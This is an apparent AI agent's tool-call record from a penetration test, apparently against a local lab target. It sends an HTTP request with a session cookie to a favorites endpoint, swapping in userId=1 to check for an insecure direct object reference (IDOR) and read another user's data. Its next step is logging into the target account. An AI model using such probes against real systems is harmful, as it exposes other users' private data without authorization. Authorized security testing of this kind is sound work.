# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 读取userId=1收藏餐厅接口验证IDOR数据访问","directly_call_identifier":"probe_userid1_fav","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv","method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32857/api/get_favorite_restaurants.php?userId=1"},"identifier":"probe_userid1_fav","next_movements":[{"id":"login_target_account","op":"doing"}],"server_name":""}
```

